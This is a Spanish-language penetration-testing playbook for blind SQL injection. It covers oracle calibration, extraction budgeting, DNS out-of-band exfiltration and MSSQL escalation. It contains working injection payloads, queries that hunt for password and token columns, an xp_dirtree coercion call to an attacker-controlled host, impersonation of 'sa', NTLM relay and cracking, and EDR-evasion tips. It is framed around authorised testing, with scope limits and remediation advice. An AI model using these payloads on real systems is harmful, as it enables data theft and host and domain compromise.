---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
  - Tipo/Playbook
Descripción: "El procedimiento de la SQLi ciega - elegir canal, calibrar el oráculo, calcular el presupuesto antes de lanzar y la rama MSSQL hacia el host"
Fecha de actualización: 2027-01-02
Nota previa: "[[14 - Defensa contra Blind SQL Injection]]"
Nota siguiente: ""
Area: "[[SQLi Blind.base|SQLi Blind]]"
---

El [[10 - Playbook de SQL Injection|playbook básico]] cubre encontrar la inyección y explotarla cuando **ves** el resultado. Este cubre el caso que domina hoy: la consulta no devuelve nada, no falla visiblemente, y hay que inferir cada bit. <mark style="background: #ADCCFFA6;">Todo lo que sigue cuelga de una sola abstracción: `oraculo(condicion) → True | False | Unknown`</mark>. Construirlo bien y calibrarlo es el 80 % del trabajo; lo demás es hacerle las preguntas correctas.

Tres reglas gobiernan el procedimiento. <mark style="background: #FF5582A6;">**El presupuesto se calcula antes de escribir el bucle**</mark>: si la cuenta da 50 minutos y 1.250 peticiones, eso es una decisión que se toma y se acuerda, no un descubrimiento a mitad del volcado. <mark style="background: #8000E1A6;">**`Unknown` nunca se colapsa en `False`**</mark>: es el bug que corrompe más extracciones y no avisa. Y **el objetivo no es volcar la base de datos**, es extraer lo justo para demostrar el impacto — volcar a ciegas es inviable y, en bug bounty, motivo de expulsión del programa.

# El flujo

```mermaid
flowchart TD
    A["Inyección sospechada"] --> B["0 · Resolver el contexto"]
    B --> C{"¿Qué distingue<br>los dos casos?"}
    C -->|"Una cadena del cuerpo"| D["Canal 1 · contenido"]
    C -->|"Solo el código HTTP"| E["Canal 2 · error condicional"]
    C -->|"Un 302 / un destino"| F["Canal 5 · redirección"]
    C -->|"Nada observable"| G{"¿Conexión saliente<br>del motor?"}
    G -->|"Sí"| H["Canal 8 · OOB<br>el dato entero en un disparo"]
    G -->|"No"| I["Canal 7 · tiempo<br>último recurso"]
    D --> J["1 · Calibrar el oráculo<br>4 comprobaciones"]
    E --> J
    F --> J
    I --> K["1b · Calibrar el umbral<br>base + DELAY/2"]
    K --> J
    J --> L["2 · Presupuesto:<br>la cuenta antes del bucle"]
    L --> M["3 · Extraer:<br>alfabeto → bisección → acotar"]
    M --> N["4 · Verificar con<br>una sola pregunta"]
    H --> N
    N --> O{"¿El motor es MSSQL?"}
    O -->|"Sí"| P["5 · Del dato al host<br>y al dominio"]
    O -->|"No"| Q["6 · Reporte"]
    P --> Q
```

# Señales

| Lo que ves | Qué significa | Paso |
| - | - | - |
| `500` con una comilla, `200` con dos | Contexto **string**: la comilla es la prueba y ha cerrado la cadena | 0 |
| `500` que **persiste** con `''` | <mark style="background: #FF5582A6;">No es «no hay SQLi»: es «la comilla no era la prueba correcta»</mark>. Resuelve el contexto con aritmética (`id=3-2` ≡ `id=1` → numérico) | 0 |
| Respuesta idéntica byte a byte, pero el `500` se distingue | El canal es el **error condicional**, no el tiempo. No saltes al `SLEEP` | 1 |
| El dato sale **todo con el último carácter** del charset | Oráculo siempre `True`. Falló la comprobación del negativo trivial | 1 |
| El dato sale **todo ceros** o todo el primer carácter | Oráculo siempre `False`: el ancla no existe, y `TRUE`/`FALSE` dan la misma respuesta | 1 |
| `429` a mitad del volcado y el script sigue | <mark style="background: #FF5582A6;">`Unknown` colapsado en `False`</mark>. Lo que salga a partir de ahí es basura plausible | 1 |
| La longitud de la respuesta varía sin payload | Token CSRF, timestamp o anuncio: **descarta la longitud** como discriminante | 1 |
| Todas las condiciones dan `True` en un time-based | `base` ≥ `DELAY`, o el `timeout` del cliente es ≤ `DELAY` y cada `True` lanza excepción | 1b |
| `504` / `524` al subir el `DELAY` | <mark style="background: #FFB86CA6;">Confirma la inyección</mark>, pero el canal ha pasado de «tiempo» a «código de estado» | 1b |
| Con 4 hilos, tiempos en escalones del `DELAY` (`5, 10, 15, 20`) | El *pool* de conexiones está saturado: baja a 1 hilo | 3 |
| Un hash extraído en minúsculas que no valida | <mark style="background: #FF5582A6;">Collation insensible a mayúsculas</mark> (`SQL_Latin1_General_CP1_CI_AS`, `utf8mb4_0900_ai_ci`). Compara con `ASCII()`, no con `='a'` | 3 |
| `LEN()` devuelve 0 y el campo no es `NULL` | En MSSQL `LEN()` **ignora los espacios finales**: usa `DATALENGTH()`. O estás en la fila equivocada | 3 |
| Caracteres con nulos intercalados al leer un fichero | UTF-16 o BOM: cambia `SINGLE_CLOB` por `SINGLE_NCLOB` | 5 |
| La segunda petición DNS del mismo subdominio nunca llega | <mark style="background: #8000E1A6;">Caché del resolver</mark>: mete un nonce por consulta (`{n}.{dato}.tu.dominio`) | 1 |
| `SQL Server blocked access to STATEMENT 'OpenRowset/OpenDatasource'` | `Ad Hoc Distributed Queries` está apagado. Reactivarlo exige `sysadmin` — y si lo fueras, usarías otra vía | 5 |
| `[SMB] NTLMv2-SSP Hash : jason::SQL01:…` | Coerción lograda. <mark style="background: #FF5582A6;">No sirve para Pass-the-Hash</mark>: o se crackea (`hashcat -m 5600`) o se relayea | 5 |
| `nt service\mssqlserver` de `xp_cmdshell whoami` | Cuenta de servicio. Con `SeImpersonatePrivilege` (lo tiene casi siempre) se escala a `SYSTEM` | 5 |
| `proof.txt` de SQLMap diciendo que lo trates como falso positivo | Hazle caso. Una blind reportada sin verificar es la más fácil de que sea falsa | 6 |

> [!danger]+ Sin control, no hay oráculo
> Lo que hay que tener montado antes de la primera pregunta:
> - **Línea base medida, no supuesta**: 10 peticiones sin payload, guardando la **mediana** y el **percentil 95**. La media engaña con cualquier pico.
> - <mark style="background: #FF5582A6;">**`timeout` del cliente cómodamente mayor que el `DELAY`**</mark>. Dejar `timeout=5` con `DELAY=5` hace que toda condición verdadera lance excepción y el oráculo devuelva `False` sistemáticamente. Es el error de implementación más repetido.
> - **`requests.Session()`**, que reutiliza la conexión TCP/TLS y mantiene las cookies. Si la sesión caduca, el oráculo empieza a devolver `Unknown`: detéctalo y renuévala.
> - **Checkpoint a disco por carácter** y memoización de `q → resultado`. Un volcado de 40 minutos que muere en el 39 sin checkpoint se repite entero.
> - **Para OOB: dominio con delegación `NS` propia** o `interactsh`. Ojo con la licencia: el Collaborator **público** prohíbe usarlo para exfiltrar datos; para eso hace falta un servidor privado.
> - **Nada de `assert` en código desatendido**: Python los elimina con `-O` y te quedas sin calibración justo cuando no miras.

# 0 · Resolver el contexto antes que nada

Antes de construir oráculo alguno, hay que saber **dónde** cae la inyección, porque el payload depende de ello y un contexto mal resuelto produce horas de falsos negativos.

El `500` ante una comilla simple es el indicio clásico. La confirmación obligatoria es la **prueba de las dos comillas**: `''` debe devolver `200`. Y aquí está el matiz que descarta inyecciones reales: <mark style="background: #FFB8EBA6;">esa prueba solo decide en contexto de string</mark>. En un parámetro numérico no hay comilla que cerrar, así que `''` seguirá dando `500` sin haber refutado nada. Antes de abandonar, resuelve el contexto con aritmética: si `id=3-2` devuelve lo mismo que `id=1`, el parámetro es numérico y se ataca sin comillas.

**Dónde buscar el punto de inyección**, porque en una app moderna casi nunca es el login. Los candidatos, con su razón estructural: son código escrito aparte, para una consulta «trivial», que no pasó por la misma revisión que el formulario de acceso.

| Superficie | Por qué |
| - | - |
| Validación asíncrona (`/api/check-username`, `/check-email`, `/validate-coupon`) | Doce líneas que nadie audita, y consultan la BD |
| Autocompletado y *typeahead* (`/api/suggest?q=`) | Además suele usar `LIKE` |
| Contadores y badges (`/api/unread?folder=`) | — |
| Exportación e informes, con `ORDER BY` dinámico | El `ORDER BY` **no es parametrizable**: la defensa correcta es allow-list |
| Webhooks y callbacks de pasarelas | Nadie los fuzzea porque no están en la UI |
| <mark style="background: #FF5582A6;">**Cabeceras**: `User-Agent`, `Referer`, `X-Forwarded-For`, `Host` y las personalizadas</mark> | Se registran en BD desde un `INSERT` de telemetría |

Las cabeceras merecen el párrafo aparte porque explican **cuándo el canal está decidido de antemano**: un `INSERT INTO userAgents (...)` de analítica no influye en nada de lo que se renderiza, no deja filas que contar, y su excepción la traga un `try/catch` para que la métrica no rompa la página. <mark style="background: #8000E1A6;">Lo único que esa consulta puede alterar es cuánto tarda la petición</mark>. Por eso en logging, auditoría, rate limiting, detección de fraude y fingerprinting el canal temporal es el primero a probar — y conviene saber que SQLMap **no mira** `User-Agent` ni `Referer` por debajo de `--level=3`, ni `Host` por debajo de `--level=5`.

El bundle de la SPA contiene la lista completa de rutas de la API, incluidas las que la interfaz no usa: es el inventario gratis de esta fase. Y vigila los **parámetros codificados** (base64 con JSON dentro): decodificar, inyectar y re-codificar es lo que destapó la blind de Uber.

# 1 · Elegir el canal y calibrar el oráculo

**El orden de pruebas**, de más limpio a más ruidoso. Cada escalón hacia abajo es un orden de magnitud más lento, y el error caro es saltar directo al time-based —el canal de los tutoriales— sin comprobar antes si una cadena o el código de estado ya distinguían los dos casos.

| # | Canal | Bits/petición | Validación mínima |
| - | - | - | - |
| 1 | **Contenido** (cadena literal) | 1 | `1=1` vs `1=0` |
| 2 | **Error condicional** | 1 | El `500` es estable en el caso verdadero |
| 3 | Longitud de la respuesta | 1 | <mark style="background: #FF5582A6;">Tres medidas sin payload, estables</mark> |
| 4 | Código HTTP | 1–**1,58** si hay tres códigos | El WAF no contamina el código |
| 5 | Redirección | 1 | `allow_redirects=False` |
| 6 | Caché (1.ª vs 2.ª petición) | 1 | Raro; aparece en APIs con capa de caché |
| 7 | **Tiempo** | 1 | Línea base + escalado proporcional |
| 8 | **OOB** (no es un oráculo) | **todo el dato** | Callback recibido con el nonce |

El **error condicional** es el que más veces salva un engagement y el que falta en casi todo el material, porque funciona cuando la respuesta es byte a byte idéntica:

```sql
-- MSSQL / PostgreSQL: división por cero si la condición es verdadera
' AND 1=(SELECT CASE WHEN (<cond>) THEN 1/0 ELSE 1 END)--
-- MySQL: subconsulta que devuelve dos filas
' AND (SELECT IF((<cond>), (SELECT 1 UNION SELECT 2), 1))--
```

**Anclar la condición.** Se cuelga de un dato que existe, y <mark style="background: #FFB8EBA6;">**siempre** entre paréntesis</mark>: sin ellos, una condición compuesta se mezcla con la precedencia del `AND` externo y el oráculo miente.

```sql
maria' AND (<cond>)-- -        -- ancla a una fila conocida
' OR 1=1 AND (<cond>)-- -      -- ancla universal: no depende de ningún dato concreto,
                               -- a cambio de devolver la tabla entera en cada petición
```

**El contrato: tres resultados, no dos.**

| Resultado | Qué hacer |
| - | - |
| `True` / `False` | Seguir |
| **`Unknown`** (429, 5xx, timeout, respuesta sin ninguno de los dos marcadores) | <mark style="background: #8000E1A6;">**Reintentar con backoff, nunca interpretar**</mark> |

**Las cuatro comprobaciones de calibración**, cada una caza un fallo distinto:

1. `oracle("1=1") is True` → el contexto y el comentario son correctos.
2. `oracle("1=0") is False` → el discriminante no está invertido ni es constante. <mark style="background: #FFB86CA6;">La que más veces salva el trabajo</mark>.
3. `oracle("(SELECT COUNT(*) FROM Users) > 0") is True` → depende de datos reales.
4. La misma pregunta tres veces, el mismo resultado → estabilidad.

**Si el canal es el tiempo**, hay dos calibraciones más. El umbral **no es `> DELAY`**: el tiempo total es `base + retardo`, y si `base` es de 6 s con un `DELAY` de 5, el caso falso también supera el umbral y el oráculo devuelve `True` a todo.

```text
umbral = base_mediana + DELAY / 2
DELAY  ≥ 3 × (p95 − mediana), con un mínimo de 2 s
```

Y el `DELAY` se elige de la **dispersión** medida, no a ojo. Para comprar fiabilidad sin subirlo, **voto por mayoría** solo en las preguntas cuyo tiempo cae cerca del umbral (±25 %), no en todas.

El protocolo que confirma que el retardo es tuyo: línea base · control a `'0:0:0'` (debe medir como la base) · **escalado a 2, 5 y 10 s** — la firma inequívoca es que el tiempo crezca proporcionalmente a tu número, porque ni la red ni un rate limit obedecen a tu parámetro — · tres medidas por payload.

> [!important]+ Dos gotchas de motor que rompen el payload temporal
> <mark style="background: #FF5582A6;">En MSSQL, `WAITFOR DELAY` es una **sentencia**, no una función</mark>: no existe `AND WAITFOR DELAY '0:0:5'`. Hace falta un `;` que abra una sentencia nueva, es decir, *stacked queries* — que MSSQL permite por defecto, pero si el punto de inyección está dentro de un paréntesis o una subconsulta, no hay primitiva de espera limpia. MySQL y PostgreSQL no tienen este problema: `SLEEP()` y `pg_sleep()` son funciones.
>
> **Si `SLEEP`/`WAITFOR` está filtrado**, la alternativa universal es gastar CPU: `BENCHMARK(5000000, SHA1('x'))` en MySQL, un producto cartesiano sobre `sysusers` en MSSQL, `generate_series(1,20000000)` en PostgreSQL. <mark style="background: #8000E1A6;">Eso es literalmente un DoS a pequeña escala</mark>: calibra con un valor bajo, verifica que el retardo es de 1–2 s y no de 30, y **no lo paralelices**. En bug bounty suele estar fuera de alcance.
>
> Y hay un techo al `DELAY` que no es tu paciencia: Cloudflare corta a 100 s (`524`), un ALB a 60 (`504`), `max_execution_time` de PHP a 30. El rango útil es **2–10 segundos**.

# 2 · El presupuesto

Esta es la cuenta que separa un pentest profesional de uno que se queda a medias, y se hace **antes** del bucle. Para `DELAY = 5 s` y ~50 % de respuestas verdaderas (una falsa responde al instante, así que el coste medio es ~2,5 s por pregunta):

| Dato | Preguntas | Tiempo |
| - | - | - |
| `LEN(DB_NAME())` | 6 | ~15 s |
| `DB_NAME()` (8 car., alfabeto `a-z`) | 40 | ~2 min |
| 10 nombres de tabla (12 car. de media) | 650 | **~27 min** |
| 6 columnas de la tabla objetivo | ~400 | ~17 min |
| Un hash de 32 car. (alfabeto hex) | 134 | ~6 min |
| **Volcado «mínimo»** | **~1.250** | **~52 min** |

<mark style="background: #FF5582A6;">Una hora y 1.250 peticiones casi idénticas al mismo endpoint, para un hash</mark>. Multiplícalo por una tabla de usuarios y tienes la respuesta a por qué volcar a ciegas no es una opción.

El **techo teórico** contra el que se compite: un oráculo binario transmite exactamente **un bit** por petición, así que identificar un símbolo de un alfabeto de tamaño `A` cuesta como mínimo `log₂(A)` preguntas. La bisección y el bit a bit **alcanzan ese mínimo**: no hay algoritmo mejor. <mark style="background: #8000E1A6;">Por eso, una vez que bisecas, solo quedan tres palancas: reducir el alfabeto, encontrar un canal de más de dos estados, y paralelizar</mark>.

# 3 · Extraer

**Primero mira qué estás extrayendo**, que es la optimización más barata que existe y casi nadie aplica:

| Qué extraes | Alfabeto | Preguntas/carácter |
| - | - | - |
| Hash hex (MD5/SHA) | `0-9a-f` | **4** |
| Dato numérico (versión, ID, `COUNT`) | — | **4**, o mejor: bisecar el número entero |
| GUID | `0-9a-f-` | 5 |
| Nombre de tabla o columna | `a-z0-9_` | 6 |
| Contraseña o texto libre | imprimible 32-126 | 7 |

Extraer un hash MD5 de 32 caracteres con alfabeto hex son **128** peticiones; con el alfabeto completo, 224. Y si el dato es numérico, lo correcto no es sacar sus dígitos: es **bisecar el valor** (`AND id > 5000`).

**Bisección o bit a bit**, que cuestan lo mismo (~7 preguntas/carácter) pero no son intercambiables:

| | Bisección | SQL-Anding (bit a bit) |
| - | - | - |
| Aprovecha un alfabeto reducido | **Sí** (hex → 4) | No: siempre 7 bits |
| Preguntas de un carácter | Dependientes → secuenciales | **Independientes → paralelizables** |
| Tolerancia a una respuesta errónea | <mark style="background: #FF5582A6;">Catastrófica: desvía el rango y todo lo posterior de ese carácter sale mal</mark> | Local: un bit, un carácter detectable como basura |

Esa última fila decide en entorno ruidoso. Con `Unknown` bien tratado el problema desaparece, pero es la razón por la que el bit a bit se percibe como más robusto, y por la que es el idóneo para máxima paralelización: todas las preguntas de todos los caracteres son independientes.

**Compara con `ASCII()`, no con `='a'`.** Las collations por defecto de los dos motores grandes son insensibles a mayúsculas (`SQL_Latin1_General_CP1_CI_AS`; `utf8mb4_0900_ai_ci`, insensible además a acentos). <mark style="background: #8000E1A6;">Extraes un hash en minúsculas que no funciona y pierdes una hora buscando el fallo en el script</mark>. `ASCII()` es una comparación numérica, inmune a la collation: esa es la razón real por la que todos los payloads de blind usan `ASCII()`. La alternativa es forzar `COLLATE Latin1_General_BIN` o `BINARY`.

**Para recorrer filas, el `ORDER BY` no es opcional.** Sin orden determinista, el `OFFSET 3` de la petición que saca la longitud puede no ser la misma fila que el `OFFSET 3` de la que saca los caracteres, y obtienes una cadena de Frankenstein. En MSSQL no hay `LIMIT`: es `ORDER BY … OFFSET n ROWS FETCH NEXT 1 ROWS ONLY`.

**Las dos optimizaciones que de verdad recortan el presupuesto** no están en el algoritmo, están en preguntar menos cosas:

```sql
-- 1. Agregar: una sola cadena con todo el esquema, una sola bisección de longitud
(SELECT STRING_AGG(TABLE_NAME + '.' + COLUMN_NAME, ',') FROM INFORMATION_SCHEMA.COLUMNS
   WHERE TABLE_CATALOG=DB_NAME())            -- MSSQL 2017+; antes, FOR XML PATH('')

-- 2. Filtrar: no enumeres el esquema, BUSCA lo que quieres
   WHERE COLUMN_NAME LIKE '%pass%' OR COLUMN_NAME LIKE '%token%'
      OR COLUMN_NAME LIKE '%secret%' OR COLUMN_NAME LIKE '%key%'

-- 3. Acotar: pregunta DÓNDE está el dato antes de preguntar QUÉ carácter es
SELECT CHARINDEX('connectionString', BulkColumn) FROM OPENROWSET(...) AS x
```

<mark style="background: #FFB86CA6;">Bisecar un `CHARINDEX` cuesta ~20 peticiones y reduce un volcado de 28.000 a 1.400</mark>. Es el principio que recorre toda la extracción ciega: cada pregunta debe eliminar el máximo de espacio de búsqueda, y preguntar *dónde está* elimina mucho más que preguntar *qué carácter sigue*.

**Paralelizar, con la prueba previa de 30 segundos.** Se repite que el time-based no se paraleliza; es más matizado: cada hilo cronometra su propia petición, así que dos retardos solapados no se estorban. El problema real es que si el servidor no puede atender N peticiones a la vez —*pool* de conexiones pequeño, pocos workers de PHP-FPM— las peticiones se **encolan** y todas tardan, dando `True` a todo. Lanza cuatro `WAITFOR` en paralelo y mira los tiempos: `[5.1, 5.2, 5.1, 5.2]` se pueden paralelizar; `[5.1, 10.2, 15.3, 20.4]` significa un hilo. Y con muchos hilos, un rate limit por ventana deslizante hace que **todos** reciban `Unknown` a la vez.

**Verificar, siempre.** Una sola petición al final detecta cualquier corrupción acumulada:

```sql
CAST(password AS VARBINARY) = CAST('<extraido>' AS VARBINARY)
```

La variante con `CAST … AS VARBINARY` evita que la collation insensible te dé un falso «verificado». <mark style="background: #8000E1A6;">Este paso convierte un volcado «probablemente correcto» en uno demostrado</mark>, y es obligatorio si el dato va a un informe o a hashcat.

**Si el tiempo tampoco funciona** —porque el `INSERT` se encola en un broker y el `SLEEP` se ejecuta en el worker *después* de que tu petición haya respondido— la inyección existe, es explotable, y solo la delata el OOB. El canal DNS funciona ahí porque una resolución no es una conexión directa: el resolver del objetivo pregunta a la raíz, a los TLD y al autoritativo de tu dominio, así que el dato llega **aunque el objetivo no tenga salida HTTP**, que es lo último que un firewall bloquea. Sus límites: 63 bytes por *label*, 253 el nombre, charset `A-Za-z0-9-` e insensible a mayúsculas — de ahí que haya que codificar en **hex o base32**, nunca base64 (usa `+`, `/` y distingue mayúsculas). Y OOB **no es universal**: es la joya de MSSQL (`xp_dirtree`, ejecutable por `public` en muchas instalaciones) y de Oracle, y una rareza en LAMP — MySQL solo sobre Windows, PostgreSQL prácticamente nunca.

# 4 · Rama MSSQL: del dato al host y al dominio

Si el motor es MSSQL, el objetivo del engagement cambia: <mark style="background: #FFB86CA6;">en MySQL vas a por los datos; en MSSQL vas a por el host y, desde ahí, a por el dominio</mark>. Tres propiedades lo permiten: corre como servicio de Windows con una cuenta de dominio, soporta *stacked queries* por defecto, y trae primitivas de sistema integradas.

El orden de comprobaciones, de más barato a más caro:

1. **`IS_SRVROLEMEMBER('sysadmin')`** — una pregunta al oráculo.
2. Si no eres `sysadmin`, **no cierres la vía**: comprueba `IMPERSONATE` sobre un login privilegiado (`EXECUTE AS LOGIN='sa'` te convierte en `sa` sin contraseña, y resuelve muchos engagements por una consulta).
3. **`SELECT name FROM sys.servers`** — los servidores vinculados son un pivote con credenciales incluidas, y es habitual que el enlace esté configurado con una cuenta **más** privilegiada en el destino. Forman cadenas (`SQL01 → SQL02 → SQL03`): `EXEC('SELECT @@version') AT [SQL02]`, o `Get-SQLServerLinkCrawl` de PowerUpSQL para recorrerlas.
4. **`xp_dirtree '\\tu.ip\x'`** — coerción de autenticación. <mark style="background: #FF5582A6;">No requiere `sysadmin`</mark>, así que es viable donde `xp_cmdshell` ni se plantea.
5. **`OPENROWSET(BULK …)`** para leer ficheros, si hay `ADMINISTER BULK OPERATIONS` **y** `Ad Hoc Distributed Queries` encendido (apagado por defecto).
6. **`xp_cmdshell`** solo con `sysadmin`, y sabiendo lo que deja.

El gotcha del NetNTLMv2, que cuesta horas a quien no lo sabe: <mark style="background: #8000E1A6;">**no es el hash NT**</mark>, es la respuesta de un desafío-respuesta ligada a ese desafío concreto. No se puede reinyectar con Pass-the-Hash. Las dos únicas salidas son crackearlo (`hashcat -m 5600`; las cuentas de servicio de SQL suelen tener contraseñas viejas y reutilizadas, justo el perfil que cae) o **relayearlo** en tiempo real — y lo que lo bloquea es el *signing*: SMB signing en el destino, o `LdapEnforceChannelBinding` para LDAP.

Y el de la lectura de ficheros: `OPENROWSET(BULK)` también acepta **rutas UNC**, así que leer un fichero de un share remoto dispara la misma coerción. Por eso `ADMINISTER BULK OPERATIONS` es más peligroso de lo que parece. Para descubrir rutas antes de leer, la consulta que casi nadie hace y la más barata es `SELECT physical_name FROM sys.master_files`: te dice la unidad y si el despliegue es estándar, y `C:\inetpub\wwwroot` deja de ser una suposición.

> [!warning]+ OPSEC de la rama MSSQL
> <mark style="background: #FF5582A6;">`sqlservr.exe` lanzando `cmd.exe` o `powershell.exe` es una de las firmas que todo EDR moderno detecta</mark>, regla ASR de Defender incluida. Reactivar `xp_cmdshell` escribe además en el error log de SQL Server y genera el evento de `sp_configure`. Si lo usas, déjalo en `0` al terminar.
>
> Las **CLR assemblies** son la vía preferida con Blue Team activo, porque se ejecutan dentro de `sqlservr.exe` sin proceso hijo. Las otras alternativas, por sigilo: OLE Automation (`sp_OACreate`), jobs del SQL Server Agent, `xp_regwrite`, y el linked server donde sí seas `sysadmin`.
>
> Y descargar un `nc.exe` a disco es la forma más detectable de montar la shell: firma AV conocida, y `downloadfile` + ejecución desde `C:\Windows\Tasks` es un patrón que cualquier EDR marca.

# 5 · Herramienta o script propio

La herramienta implementa exactamente lo que has construido a mano, más reintentos, sesión reanudable y evasión. <mark style="background: #ADCCFFA6;">Es el acelerador, no el sustituto del conocimiento</mark>.

Las opciones de SQLMap que cambian el resultado en un caso ciego: `--technique=B|T` (siempre que sepas cuál es: recorta la detección a una fracción) · **`--prefix`/`--suffix`**, la de mayor impacto, porque con el contexto resuelto a mano encuentra lo que antes no veía · `--string`/`--not-string` cuando la autocalibración falla · `--code=200` si el discriminante es el código · `--time-sec` y **`--threads 1` en time-based** salvo que hayas pasado el test de paralelización · `--no-cast`/`--hex` para datos corruptos · **`--proof`**, que reverifica y escribe un veredicto.

Dos cosas ahorran más tiempo que cualquier ajuste de velocidad: **el fichero de sesión** (SQLMap reanuda donde se cortó; no uses `--flush-session` por costumbre) y **`--proof`** antes de dar por buena cualquier blind.

`ghauri` no es «una segunda opinión genérica»: es la herramienta de **tres casos concretos** — `--fetch-using=between` cuando el filtro bloquea `>` y `<`, `--safe-chars` cuando el URL-encoding rompe la petición, y `--confirm` cuando la página inestable produce falsos positivos. A cambio no tiene UNION, ni tamper, ni lectura de ficheros, y cubre cuatro motores frente a treinta y uno.

**Cuándo el script propio gana**: oráculo no estándar (un campo de un JSON anidado, un correo, una métrica), petición no reproducible sin lógica (HMAC, nonce, más de dos pasos), [[07 - SQL Injection de segundo orden|segundo orden]] y flujos multi-paso. Y cuando la herramienta falla, lo más probable es que el problema sea **el contexto o el oráculo**, no el binario: eso se arregla con `--prefix`/`--suffix` y confirmación manual, no cambiando de herramienta. Para un solo dato con el contexto ya resuelto, Burp Intruder con *Grep - Extract* lo saca sin fichero de sesión ni huella de sqlmap; Turbo Intruder expresa oráculos que sqlmap no sabe formular.

# 6 · Reporte

| Pieza | Por qué el triaje la pide |
| - | - |
| El **valor verificado** con una sola pregunta de igualdad binaria | Distingue un volcado demostrado de uno «probablemente correcto» |
| El **canal y el discriminante** exactos | Es lo que permite al equipo reproducirlo sin tu script |
| Para time-based, la **línea base y el escalado** | Un retardo suelto no prueba nada: la proporcionalidad sí |
| **Un solo dato**, no la tabla | `@@version`, `DB_NAME()`, `SYSTEM_USER` o un hash bastan. Volcar es abuso |
| En MSSQL, **hasta dónde llega** | «La cuenta es `sysadmin`» o «`xp_dirtree` es ejecutable por `public`» cambia la severidad de *data leak* a *compromiso de host* |
| El **rastro** que deja | Cientos de peticiones casi idénticas al mismo endpoint con micro-variaciones; respuestas que alternan entre dos tamaños o entre rápido y lento; DNS saliente del servidor de BD a dominios de alta entropía; `sqlservr.exe` originando SMB |
| Corrección | Consulta parametrizada · **allow-list** para identificadores y `ORDER BY`, que no son parametrizables · privilegio mínimo en MSSQL (revocar `xp_dirtree` a `public`, no conceder `IMPERSONATE`, dejar apagadas las opciones) · y **rate limiting por endpoint**, que es <mark style="background: #FFB86CA6;">la única defensa que ataca el **coste** del ataque en vez de su posibilidad</mark> — contra una blind que necesita miles de peticiones, encarecer cada una es desproporcionadamente efectivo |

> [!danger]+ Límites de alcance
> - <mark style="background: #FF5582A6;">Una extracción ciega es, por construcción, el patrón más fácil de detectar que existe</mark>. Antes de lanzarla, confirma que el alcance lo permite y **acuerda una ventana**: una hora de peticiones con `WAITFOR` es indistinguible de un ataque real y ocupa conexiones del pool.
> - **En bug bounty, demuéstralo con un solo valor.** Volcar miles de filas de datos personales es, además de inviable, motivo de expulsión del programa.
> - **Las consultas pesadas (`BENCHMARK`, productos cartesianos) degradan la aplicación para todos los usuarios.** No las paralelices y calíbralas bajas; en bug bounty suelen estar fuera de alcance.
> - **El servidor público de Burp Collaborator prohíbe usarlo para exfiltrar datos.** Para eso, servidor privado o `interactsh`.
> - **RCE y coerción son compromiso de host y de dominio, no «probar una web».** Demuestra el RCE con un comando inocuo (`whoami`, una petición OOB) y no establezcas shell sin autorización explícita; si reactivas `xp_cmdshell`, déjalo en `0`.

# Criterio de abandono

- <mark style="background: #FF5582A6;">El `500` persiste con `''`</mark> → no abandones todavía: resuelve el contexto con aritmética. Puede ser numérico, y la comilla no era la prueba.
- <mark style="background: #FF5582A6;">El oráculo no pasa la comprobación 2 (`1=0` devuelve `True`)</mark> → **para el volcado**. Lo que salga será plausible y falso. Revisa el ancla, el discriminante y, si es temporal, el umbral.
- <mark style="background: #FF5582A6;">La longitud de la respuesta es el único discriminante y varía sin payload</mark> → el canal no sirve. Baja al siguiente escalón antes de intentar filtrar el ruido.
- <mark style="background: #FF5582A6;">El `DELAY` empieza a producir `504`/`524`</mark> → ya has confirmado la inyección. Cambia de canal al código de estado y deja de subir el retardo.
- <mark style="background: #FF5582A6;">Ni contenido, ni error, ni tiempo, y el motor es MySQL sobre Linux</mark> → no hay canal OOB fiable. Vuelve al time-based con consulta pesada o acepta que la inyección no es explotable a ciegas desde ahí.
- <mark style="background: #FF5582A6;">El presupuesto da más de una o dos horas</mark> → no lances el bucle. Recorta: filtra con `LIKE` en vez de enumerar, agrega el esquema en una cadena, acota con `CHARINDEX`, y extrae un solo dato.
- <mark style="background: #FF5582A6;">El rate limit corta a mitad y no hay checkpoint</mark> → para, añade el checkpoint y la memoización, y reanuda. Relanzar el volcado entero duplica el ruido sin aportar nada.
- <mark style="background: #FF5582A6;">`--proof` dice falso positivo</mark> → lo es, hasta que lo confirmes a mano con dos condiciones de resultado conocido. Una blind reportada sin verificar es la forma más rápida de que un informe pierda credibilidad.

> [!info]+ Notas que sostienen cada paso
> [[00 - Introducción a MSSQL|00 · T-SQL, `sys.*` y servidores vinculados]] · [[01 - Introducción a Blind SQL Injection|01 · el oráculo y los cuatro canales]] · [[02 - Identificar SQLi basada en booleanos|02 · el punto de inyección moderno y el discriminante]] · [[03 - Diseño del oráculo booleano|03 · el contrato de tres estados y la calibración]] · [[04 - Extracción de datos boolean-based|04 · collation, `OFFSET` y verificación]] · [[05 - Optimización de la extracción|05 · el techo de un bit y las tres palancas]] · [[06 - Identificar SQLi basada en tiempo|06 · cabeceras, protocolo de medición y timeouts]] · [[07 - Diseño del oráculo temporal|07 · el umbral y el test de paralelización]] · [[08 - Extracción de datos time-based|08 · el presupuesto y la agregación]] · [[09 - Exfiltración Out-of-Band por DNS|09 · OOB, codificación y caché DNS]] · [[10 - MSSQL ejecución de comandos con xp_cmdshell|10 · RCE y sus alternativas]] · [[11 - MSSQL robo de hashes NetNTLM|11 · coerción, crackeo y relay]] · [[12 - MSSQL lectura de archivos|12 · `OPENROWSET` y la lectura acotada]] · [[13 - Herramientas para Blind SQLi|13 · SQLMap, ghauri y el script propio]] · [[14 - Defensa contra Blind SQL Injection|14 · privilegio mínimo y detección]].
>
> Transversales: [[01 - Oráculos no convencionales]] (el catálogo completo de canales) · [[02 - Evasión de filtros y WAF a fondo]] · [[03 - Detección y telemetría de SQL injection]] · [[04 - Arsenal de herramientas para SQL injection]] · [[00 - Inyección en identificadores y cláusulas no parametrizables]].
>
> El descubrimiento y la explotación con salida visible son el sub-tema básico: [[10 - Playbook de SQL Injection]]. El procedimiento white-box y las técnicas que lo acompañan —filtro, error-based, segundo orden y escalada en PostgreSQL— están en [[15 - Playbook de SQL Injection avanzada]].
